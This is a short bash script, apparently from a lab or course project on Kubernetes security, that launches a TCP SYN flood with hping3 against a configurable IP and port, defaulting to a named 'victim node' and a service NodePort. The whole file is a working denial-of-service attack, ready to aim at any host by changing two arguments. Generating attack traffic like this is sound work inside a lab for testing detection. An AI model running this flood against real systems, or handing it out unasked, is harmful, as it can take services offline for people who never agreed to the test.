#!/usr/bin/env bash
# ==============================================================================
# Script: hping3_syn_flood.sh
# Purpose: Step 3 Attack Simulation - TCP SYN Flood against target Pod/Service
# Usage:
#   ./attacks/hping3_syn_flood.sh [TARGET_IP] [TARGET_PORT] [COUNT]
# ==============================================================================

set -euo pipefail

TARGET_IP="${1:-172.17.15.183}"   # Default: victim node vgst-04
TARGET_PORT="${2:-30080}"           # NodePort of bucketlist service
COUNT="${3:-50000}"                  # Default 50k packets for SYN flood
DATA_SIZE="${DATA_SIZE:-120}"
WINDOW_SIZE="${WINDOW_SIZE:-10}"

echo "=========================================================="
echo " [!] Launching SYN Flood Attack Simulation (hping3)"
echo " Target IP   : ${TARGET_IP}"
echo " Target Port : ${TARGET_PORT}"
echo " Packet Count: ${COUNT}"
echo " Data Size   : ${DATA_SIZE} bytes"
echo " Window Size : ${WINDOW_SIZE}"
echo "=========================================================="

if ! command -v hping3 &>/dev/null; then
    echo "[x] Error: 'hping3' is not installed."
    echo "    Install it via: sudo apt-get update && sudo apt-get install -y hping3"
    exit 1
fi

echo "[*] Commencing attack. Press Ctrl+C to terminate early..."

# Exact command pattern from Project Description:
# sudo hping3 -V -c 10000000 -d 10000000 -S -p {port} --flood -w 10 {ip-address}
sudo hping3 -V \
    -c "${COUNT}" \
    -d "${DATA_SIZE}" \
    -S \
    -p "${TARGET_PORT}" \
    --flood \
    -w "${WINDOW_SIZE}" \
    "${TARGET_IP}"

echo "[+] Attack simulation completed."
